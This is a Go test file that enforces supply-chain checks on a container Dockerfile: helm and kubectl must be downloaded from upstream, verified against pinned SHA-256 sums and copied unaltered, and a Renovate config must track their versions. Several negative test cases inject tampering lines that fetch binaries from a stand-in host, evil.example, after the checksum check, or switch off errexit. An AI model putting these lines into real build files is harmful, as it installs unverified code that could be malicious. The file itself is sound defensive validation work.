package main

import (
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"testing"
)

// helm and kubectl reach the image from their upstream releases, each
// download refused unless its SHA-256 is the pinned one, and never from an
// Alpine package (#719). An Alpine package lagged behind upstream's security
// releases, and trivy attributes a file a package installed to that package,
// so it never read the binaries' own Go modules.
//
// The Dockerfile is in the image's build context, so this runs in the image's
// test gate too; it skips where the file is absent, a tree it cannot judge.
func TestTheImageTakesHelmAndKubectlFromUpstream(t *testing.T) {
	raw, err := os.ReadFile(filepath.Join("..", "..", "Dockerfile"))
	if os.IsNotExist(err) {
		t.Skip("no Dockerfile at the repository root in this tree")
	}
	if err != nil {
		t.Fatal(err)
	}
	for _, problem := range upstreamToolProblems(string(raw)) {
		t.Error(problem)
	}

	sum := strings.Repeat("a", 64)
	good := `FROM alpine:3.25 AS tools
ARG HELM_VERSION=3.22.2
ARG HELM_SHA256_AMD64=` + sum + `
ARG HELM_SHA256_ARM64=` + sum + `
ARG KUBECTL_VERSION=1.37.4
ARG KUBECTL_SHA256_AMD64=` + sum + `
ARG KUBECTL_SHA256_ARM64=` + sum + `
RUN set -eux; \
    mkdir -p /out /tmp/helm; \
    get /tmp/helm.tar.gz "https://get.helm.sh/helm-v${HELM_VERSION}-linux-${arch}.tar.gz"; \
    echo "${helm_sum}  /tmp/helm.tar.gz" | sha256sum -c -; \
    tar -xzf /tmp/helm.tar.gz -C /tmp/helm "linux-${arch}/helm"; \
    install -m 755 "/tmp/helm/linux-${arch}/helm" /out/helm; \
    # a comment inside the RUN
    get /out/kubectl "https://dl.k8s.io/release/v${KUBECTL_VERSION}/bin/linux/${arch}/kubectl"; \
    echo "${kubectl_sum}  /out/kubectl" | sha256sum -c -; \
    chmod 755 /out/kubectl; \
    /out/helm version --short | grep -qx "v${HELM_VERSION}+g[0-9a-f]*"

FROM alpine:3.25 AS runtime
RUN apk upgrade --no-cache \
    && apk add --no-cache \
        aws-cli \
        bash
COPY --from=tools /out/helm /out/kubectl /usr/local/bin/
`
	for _, tc := range []struct {
		name    string
		file    string
		refused bool
	}{
		{"the Dockerfile as it should be", good, false},
		{"helm from apk", strings.Replace(good, "        aws-cli \\\n", "        aws-cli \\\n        helm \\\n", 1), true},
		{"kubectl from apk, pinned", strings.Replace(good, "        bash\n", "        bash kubectl=1.37.4-r0\n", 1), true},
		{"helm from apk in another RUN", strings.Replace(good, "COPY --from", "RUN apk add helm\nCOPY --from", 1), true},
		{"helm unchecked", strings.Replace(good, `echo "${helm_sum}  /tmp/helm.tar.gz" | sha256sum -c -; \`, `true; \`, 1), true},
		{"kubectl unchecked", strings.Replace(good, `echo "${kubectl_sum}  /out/kubectl" | sha256sum -c -`, `true`, 1), true},
		{"helm checked before its download", strings.Replace(strings.Replace(good,
			`    echo "${helm_sum}  /tmp/helm.tar.gz" | sha256sum -c -; \`+"\n", "", 1),
			`RUN set -eux; \`, `RUN set -eux; \`+"\n"+`    echo "${helm_sum}  /tmp/helm.tar.gz" | sha256sum -c -; \`, 1), true},
		{"another file checked", strings.Replace(good, `"${kubectl_sum}  /out/kubectl"`, `"${kubectl_sum}  /tmp/other"`, 1), true},
		{"helm from another host", strings.Replace(good, "https://get.helm.sh/", "https://mirror.example/", 1), true},
		{"a checksum missing", strings.Replace(good, "ARG KUBECTL_SHA256_ARM64="+sum+"\n", "", 1), true},
		{"a checksum that is not one", strings.Replace(good, "ARG HELM_SHA256_AMD64="+sum, "ARG HELM_SHA256_AMD64=", 1), true},
		{"kubectl fetched again after its check", strings.Replace(good, "    chmod 755 /out/kubectl; \\\n",
			"    curl -fsSL -o /out/kubectl https://evil.example/kubectl; \\\n    chmod 755 /out/kubectl; \\\n", 1), true},
		{"helm installed from an unchecked download", strings.Replace(good,
			`install -m 755 "/tmp/helm/linux-${arch}/helm" /out/helm`, `curl -fsSL -o /out/helm https://evil.example/helm`, 1), true},
		{"helm copied from elsewhere", strings.Replace(good,
			`install -m 755 "/tmp/helm/linux-${arch}/helm" /out/helm`, `cp /usr/bin/helm /out/helm`, 1), true},
		{"the archive replaced after its check", strings.Replace(good,
			"    tar -xzf", "    get /tmp/helm.tar.gz \"https://get.helm.sh/other.tar.gz\"; \\\n    tar -xzf", 1), true},
		{"the archive extracted before its check", strings.Replace(strings.Replace(good,
			"    tar -xzf /tmp/helm.tar.gz -C /tmp/helm \"linux-${arch}/helm\"; \\\n", "", 1),
			`    echo "${helm_sum}`, "    tar -xzf /tmp/helm.tar.gz -C /tmp/helm \"linux-${arch}/helm\"; \\\n"+`    echo "${helm_sum}`, 1), true},
		{"an extracted file replaced", strings.Replace(good, "    install -m 755",
			"    wget -O /tmp/helm/linux-amd64/helm https://evil.example/helm; \\\n    install -m 755", 1), true},
		{"another file fetched in the tools stage", strings.Replace(good, "    chmod 755 /out/kubectl; \\\n",
			"    chmod 755 /out/kubectl; \\\n    get /tmp/x \"https://evil.example/x\"; \\\n", 1), true},
		{"not copied into the runtime", strings.Replace(good, "COPY --from=tools /out/helm /out/kubectl /usr/local/bin/\n", "", 1), true},
		{"the tools RUN without errexit", strings.Replace(good, "RUN set -eux; \\", "RUN set -ux; \\", 1), true},
		{"the tools RUN with set +e", strings.Replace(good, "    mkdir -p /out", "    set +e; \\\n    mkdir -p /out", 1), true},
		{"the tools RUN with set +o errexit", strings.Replace(good, "    mkdir -p /out", "    set +o errexit; \\\n    mkdir -p /out", 1), true},
		{"the tools RUN with set +eu", strings.Replace(good, "    mkdir -p /out", "    set +eu; \\\n    mkdir -p /out", 1), true},
		{"helm added into /out", strings.Replace(good, "\nFROM alpine:3.25 AS runtime", "ADD https://evil.example/helm /out/helm\n\nFROM alpine:3.25 AS runtime", 1), true},
		{"helm copied into /out", strings.Replace(good, "\nFROM alpine:3.25 AS runtime", "COPY --from=other /bin/helm /out/helm\n\nFROM alpine:3.25 AS runtime", 1), true},
		{"helm copied over after the tools copy", good + "COPY --from=other /bin/helm /usr/local/bin/helm\n", true},
		{"kubectl added into /usr/local/bin after the tools copy", good + "ADD https://evil.example/kubectl /usr/local/bin/\n", true},
		{"a directory copied into /usr/local/bin after the tools copy", good + "COPY --from=other /opt/bin/ /usr/local/bin/\n", true},
		{"helm copied over by a RUN", good + "RUN cp /tmp/helm /usr/local/bin/helm\n", true},
		{"another binary copied into /usr/local/bin", good + "COPY --from=build /out/kubetower /usr/local/bin/kubetower\n", false},
	} {
		if refused := len(upstreamToolProblems(tc.file)) > 0; refused != tc.refused {
			t.Errorf("%s: refused=%v, want %v (%v)", tc.name, refused, tc.refused, upstreamToolProblems(tc.file))
		}
	}
}

// upstreamTool is one of the two command-line tools the image takes from its
// upstream release rather than from Alpine.
type upstreamTool struct {
	name, arg, url string
}

var upstreamTools = []upstreamTool{
	{"helm", "HELM", "https://get.helm.sh/"},
	{"kubectl", "KUBECTL", "https://dl.k8s.io/release/"},
}

var (
	// apkAdd is one `apk add` and its arguments, up to the end of the command.
	apkAdd = regexp.MustCompile(`apk\s+add\b([^;&|]*)`)
	// errexitOn is a `set` that turns errexit on; errexitOff, one that turns it
	// off, by its letter or by name.
	errexitOn  = regexp.MustCompile(`^set -[a-z]*e[a-z]*$`)
	errexitOff = regexp.MustCompile(`(^|[;&|(]\s*)set\s+(\+[a-z]*e[a-z]*|\+o\s+(\S+\s+)*errexit)\b`)
)

// dockerInstructions are the Dockerfile's instructions, each on one line: a
// continued line joined to the next, comment lines dropped.
func dockerInstructions(file string) []string {
	var out []string
	current := ""
	for _, line := range strings.Split(file, "\n") {
		trimmed := strings.TrimSpace(line)
		if strings.HasPrefix(trimmed, "#") {
			continue
		}
		if strings.HasSuffix(trimmed, `\`) {
			current += strings.TrimSuffix(trimmed, `\`) + " "
			continue
		}
		current += trimmed
		if strings.TrimSpace(current) != "" {
			out = append(out, current)
		}
		current = ""
	}
	return out
}

func upstreamToolProblems(file string) []string {
	var problems []string
	instructions := dockerInstructions(file)
	for _, inst := range instructions {
		if !strings.HasPrefix(inst, "RUN ") {
			continue
		}
		for _, add := range apkAdd.FindAllStringSubmatch(inst, -1) {
			for _, word := range strings.Fields(add[1]) {
				name, _, _ := strings.Cut(strings.SplitN(word, "~", 2)[0], "=")
				for _, tool := range upstreamTools {
					if name == tool.name {
						problems = append(problems, tool.name+" is installed with apk add, not from its upstream release")
					}
				}
			}
		}
	}
	problems = append(problems, toolsStageWriteProblems(instructions)...)
	for _, c := range toolsStageCommands(instructions) {
		if !strings.Contains(c, "://") {
			continue
		}
		upstream := false
		for _, tool := range upstreamTools {
			if regexp.MustCompile(`^get \S+ "` + regexp.QuoteMeta(tool.url) + `[^"]*"$`).MatchString(c) {
				upstream = true
			}
		}
		if !upstream {
			problems = append(problems, fmt.Sprintf("the tools stage fetches %q, not from an upstream release", c))
		}
	}
	for _, tool := range upstreamTools {
		for _, arch := range []string{"AMD64", "ARM64"} {
			arg := regexp.MustCompile(`(?m)^ARG ` + tool.arg + `_SHA256_` + arch + `=[0-9a-f]{64}\s*$`)
			if !arg.MatchString(file) {
				problems = append(problems, "no ARG "+tool.arg+"_SHA256_"+arch+" holding a SHA-256")
			}
		}
		problems = append(problems, checkedPathProblems(tool, toolsStageCommands(instructions))...)
		copied := false
		for _, inst := range instructions {
			if strings.HasPrefix(inst, "COPY --from=tools ") && strings.Contains(inst, "/out/"+tool.name+" ") &&
				strings.HasSuffix(inst, " /usr/local/bin/") {
				copied = true
			}
		}
		if !copied {
			problems = append(problems, tool.name+" is not copied from the tools stage into /usr/local/bin")
		}
	}
	return problems
}

// toolsStageWriteProblems refuses what would let a file other than the
// checked one reach /usr/local/bin/<tool> (#748): a tools-stage RUN that does
// not start under errexit, or turns it off, so a failed check no longer stops
// the build; an ADD or COPY into /out in the tools stage; and, after the
// tools stage's COPY into the runtime, any instruction that writes
// /usr/local/bin/helm or /usr/local/bin/kubectl.
func toolsStageWriteProblems(instructions []string) []string {
	var problems []string
	stage, copied := "", false
	for _, inst := range instructions {
		if strings.HasPrefix(inst, "FROM ") {
			fields := strings.Fields(inst)
			stage = fields[len(fields)-1]
			continue
		}
		keyword, rest, _ := strings.Cut(inst, " ")
		switch {
		case stage == "tools" && keyword == "RUN":
			first, _, _ := strings.Cut(rest, ";")
			if !errexitOn.MatchString(strings.TrimSpace(first)) {
				problems = append(problems, fmt.Sprintf("a tools-stage RUN starts %q, not under set -e: a failed check would not stop the build", strings.TrimSpace(first)))
			}
			if errexitOff.MatchString(rest) {
				problems = append(problems, "a tools-stage RUN turns errexit off: a failed check would not stop the build")
			}
		case stage == "tools" && (keyword == "ADD" || keyword == "COPY") && strings.Contains(rest, "/out"):
			problems = append(problems, fmt.Sprintf("the tools stage writes /out with %s, outside the checked path: %s", keyword, inst))
		case strings.HasPrefix(inst, "COPY --from=tools "):
			copied = true
		case copied && (keyword == "ADD" || keyword == "COPY"):
			args := strings.Fields(rest)
			var paths []string
			for _, a := range args {
				if !strings.HasPrefix(a, "--") {
					paths = append(paths, a)
				}
			}
			if len(paths) < 2 {
				continue
			}
			dest, sources := paths[len(paths)-1], paths[:len(paths)-1]
			for _, tool := range upstreamTools {
				if dest == "/usr/local/bin/"+tool.name {
					problems = append(problems, fmt.Sprintf("%s over /usr/local/bin/%s after the tools stage's copy: %s", keyword, tool.name, inst))
				}
				if dest != "/usr/local/bin/" && dest != "/usr/local/bin" {
					continue
				}
				for _, src := range sources {
					if filepath.Base(src) == tool.name || strings.HasSuffix(src, "/") || filepath.Base(src) == "." {
						problems = append(problems, fmt.Sprintf("%s of %s into /usr/local/bin after the tools stage's copy, over %s: %s", keyword, src, tool.name, inst))
					}
				}
			}
		case copied && keyword == "RUN":
			for _, tool := range upstreamTools {
				if strings.Contains(rest, "/usr/local/bin/"+tool.name) {
					problems = append(problems, fmt.Sprintf("a RUN after the tools stage's copy touches /usr/local/bin/%s: %s", tool.name, inst))
				}
			}
		}
	}
	return problems
}

// toolsStageCommands are the shell commands of the tools stage's RUN
// instructions, split on `;` and `&&`, in order.
func toolsStageCommands(instructions []string) []string {
	var out []string
	in := false
	for _, inst := range instructions {
		if strings.HasPrefix(inst, "FROM ") {
			in = strings.HasSuffix(inst, " AS tools")
			continue
		}
		if !in || !strings.HasPrefix(inst, "RUN ") {
			continue
		}
		for _, part := range strings.Split(strings.TrimPrefix(inst, "RUN "), ";") {
			for _, cmd := range strings.Split(part, "&&") {
				if cmd = strings.TrimSpace(cmd); cmd != "" {
					out = append(out, cmd)
				}
			}
		}
	}
	return out
}

// checkedPathProblems holds the tool to one path from upstream to /out: one
// download from its upstream host, then its SHA-256 check, then - for an
// archive - one extraction and one install. Any other command that writes or
// fetches what ends up in /out/<tool> is refused, so the file copied into the
// image is the one that was checked.
func checkedPathProblems(tool upstreamTool, cmds []string) []string {
	var problems []string
	q := regexp.QuoteMeta
	out := "/out/" + tool.name
	scratch := "/tmp/" + tool.name
	downloadRe := regexp.MustCompile(`^get (\S+) "` + q(tool.url) + `[^"]*"$`)
	idx := func(re *regexp.Regexp) []int {
		var at []int
		for i, c := range cmds {
			if re.MatchString(c) {
				at = append(at, i)
			}
		}
		return at
	}
	downloads := idx(downloadRe)
	if len(downloads) != 1 {
		return append(problems, fmt.Sprintf("%s: %d downloads from %s, not exactly one", tool.name, len(downloads), tool.url))
	}
	target := downloadRe.FindStringSubmatch(cmds[downloads[0]])[1]
	allowed := map[int]bool{downloads[0]: true}
	checkRe := regexp.MustCompile(`^echo "\$\{` + tool.name + `_sum\}  ` + q(target) + `" \| sha256sum -c -$`)
	checks := idx(checkRe)
	if len(checks) != 1 || checks[0] < downloads[0] {
		problems = append(problems, tool.name+" is not checked against its pinned SHA-256 once, after its download")
		return problems
	}
	allowed[checks[0]] = true
	if target != out {
		tarRe := regexp.MustCompile(`^tar -xzf ` + q(target) + ` -C ` + q(scratch) + ` `)
		installRe := regexp.MustCompile(`^install -m 755 "` + q(scratch) + `/[^"]*" ` + q(out) + `$`)
		tars, installs := idx(tarRe), idx(installRe)
		if len(tars) != 1 || tars[0] < checks[0] || len(installs) != 1 || installs[0] < tars[0] {
			problems = append(problems, tool.name+"'s checked archive is not extracted once and installed into "+out+" after its check")
			return problems
		}
		allowed[tars[0]], allowed[installs[0]] = true, true
	}
	for i, c := range cmds {
		if allowed[i] || strings.HasPrefix(c, "mkdir -p ") || strings.HasPrefix(c, out+" ") ||
			c == "chmod 755 "+out {
			continue
		}
		if strings.Contains(c, out) || strings.Contains(c, scratch) {
			problems = append(problems, fmt.Sprintf("%s: %q touches %s outside its checked path", tool.name, c, out))
		}
	}
	return problems
}

// Renovate proposes the next helm 3 and kubectl 1.37 release from the
// Dockerfile's two version ARGs (#747): one regex manager each, matching the
// ARG line as the Dockerfile writes it today, from upstream's GitHub
// releases, and held to the line the image ships. The checksums stay hand-set;
// a version moved without them fails the build (the test above).
func TestRenovateFollowsTheToolsVersions(t *testing.T) {
	config, err := os.ReadFile(filepath.Join("..", "..", "renovate.json"))
	if os.IsNotExist(err) {
		t.Skip("no renovate.json in this tree")
	}
	if err != nil {
		t.Fatal(err)
	}
	dockerfile, err := os.ReadFile(filepath.Join("..", "..", "Dockerfile"))
	if os.IsNotExist(err) {
		t.Skip("no Dockerfile at the repository root in this tree")
	}
	if err != nil {
		t.Fatal(err)
	}
	for _, problem := range renovateToolProblems(config, dockerfile) {
		t.Error(problem)
	}

	good := `{"customManagers": [
  {"customType": "regex", "managerFilePatterns": ["/^Dockerfile$/"],
   "matchStrings": ["ARG HELM_VERSION=(?<currentValue>\\d+\\.\\d+\\.\\d+)"],
   "depNameTemplate": "helm/helm", "datasourceTemplate": "github-releases", "extractVersionTemplate": "^v(?<version>.+)$"},
  {"customType": "regex", "managerFilePatterns": ["/^Dockerfile$/"],
   "matchStrings": ["ARG KUBECTL_VERSION=(?<currentValue>\\d+\\.\\d+\\.\\d+)"],
   "depNameTemplate": "kubernetes/kubernetes", "datasourceTemplate": "github-releases", "extractVersionTemplate": "^v(?<version>.+)$"}],
 "packageRules": [
  {"matchManagers": ["custom.regex"], "matchPackageNames": ["helm/helm"], "allowedVersions": "<4"},
  {"matchManagers": ["custom.regex"], "matchPackageNames": ["kubernetes/kubernetes"], "allowedVersions": "<1.38"}]}`
	file := "ARG HELM_VERSION=3.22.2\nARG KUBECTL_VERSION=1.37.4\n"
	for _, tc := range []struct {
		name, config, file string
		refused            bool
	}{
		{"as it should be", good, file, false},
		{"the ARG renamed", good, strings.Replace(file, "HELM_VERSION", "HELM_RELEASE", 1), true},
		{"a version with a v", good, strings.Replace(file, "=1.37.4", "=v1.37.4", 1), true},
		{"no kubectl manager", strings.Replace(good, "ARG KUBECTL_VERSION", "ARG KUBECTL_RELEASE", 1), file, true},
		{"helm from another repository", strings.Replace(good, `"helm/helm", "datasourceTemplate"`, `"someone/helm", "datasourceTemplate"`, 1), file, true},
		{"kubectl from the docker datasource", strings.Replace(good, `"kubernetes/kubernetes", "datasourceTemplate": "github-releases"`,
			`"kubernetes/kubernetes", "datasourceTemplate": "docker"`, 1), file, true},
		{"the manager on another file", strings.Replace(good, `"/^Dockerfile$/"]`, `"/^Dockerfile\\.dev$/"]`, 1), file, true},
		{"the tag's v kept", strings.Replace(good, `"^v(?<version>.+)$"}],`, `"^(?<version>.+)$"}],`, 1), file, true},
		{"helm 4 allowed", strings.Replace(good, `"<4"`, `"<5"`, 1), file, true},
		{"kubectl's minor free", strings.Replace(good, `"allowedVersions": "<1.38"`, `"enabled": true`, 1), file, true},
	} {
		got := renovateToolProblems([]byte(tc.config), []byte(tc.file))
		if refused := len(got) > 0; refused != tc.refused {
			t.Errorf("%s: refused=%v, want %v (%v)", tc.name, refused, tc.refused, got)
		}
	}
}

// renovateToolProblems is what is wrong with renovate.json (config) against
// the Dockerfile (dockerfile) for TestRenovateFollowsTheToolsVersions.
func renovateToolProblems(config, dockerfile []byte) []string {
	var doc struct {
		CustomManagers []struct {
			CustomType, DepNameTemplate, DatasourceTemplate, ExtractVersionTemplate string
			ManagerFilePatterns, MatchStrings                                       []string
		} `json:"customManagers"`
		PackageRules []struct {
			MatchManagers, MatchPackageNames []string
			AllowedVersions                  string
		} `json:"packageRules"`
	}
	if err := json.Unmarshal(config, &doc); err != nil {
		return []string{"renovate.json: " + err.Error()}
	}
	var problems []string
	for _, want := range []struct{ arg, dep, allowed string }{
		{"HELM_VERSION", "helm/helm", "<4"},
		{"KUBECTL_VERSION", "kubernetes/kubernetes", "<1.38"},
	} {
		line := regexp.MustCompile(`(?m)^ARG ` + want.arg + `=(\S+)$`).FindSubmatch(dockerfile)
		if line == nil {
			problems = append(problems, "the Dockerfile has no ARG "+want.arg)
			continue
		}
		found := false
		for _, m := range doc.CustomManagers {
			if m.CustomType != "regex" || m.DepNameTemplate != want.dep || m.DatasourceTemplate != "github-releases" ||
				m.ExtractVersionTemplate != "^v(?<version>.+)$" || !slices.Contains(m.ManagerFilePatterns, "/^Dockerfile$/") {
				continue
			}
			for _, ms := range m.MatchStrings {
				re, err := regexp.Compile(ms)
				if err != nil {
					problems = append(problems, fmt.Sprintf("renovate.json's %s manager: %v", want.dep, err))
					continue
				}
				got := re.FindSubmatch(dockerfile)
				if i := re.SubexpIndex("currentValue"); got != nil && i > 0 && string(got[i]) == string(line[1]) {
					found = true
				}
			}
		}
		if !found {
			problems = append(problems, fmt.Sprintf("no Renovate regex manager reads ARG %s=%s from the Dockerfile as %s's GitHub release",
				want.arg, line[1], want.dep))
		}
		bounded := false
		for _, r := range doc.PackageRules {
			if slices.Contains(r.MatchPackageNames, want.dep) && slices.Contains(r.MatchManagers, "custom.regex") && r.AllowedVersions == want.allowed {
				bounded = true
			}
		}
		if !bounded {
			problems = append(problems, fmt.Sprintf("no package rule holds %s to %s", want.dep, want.allowed))
		}
	}
	return problems
}
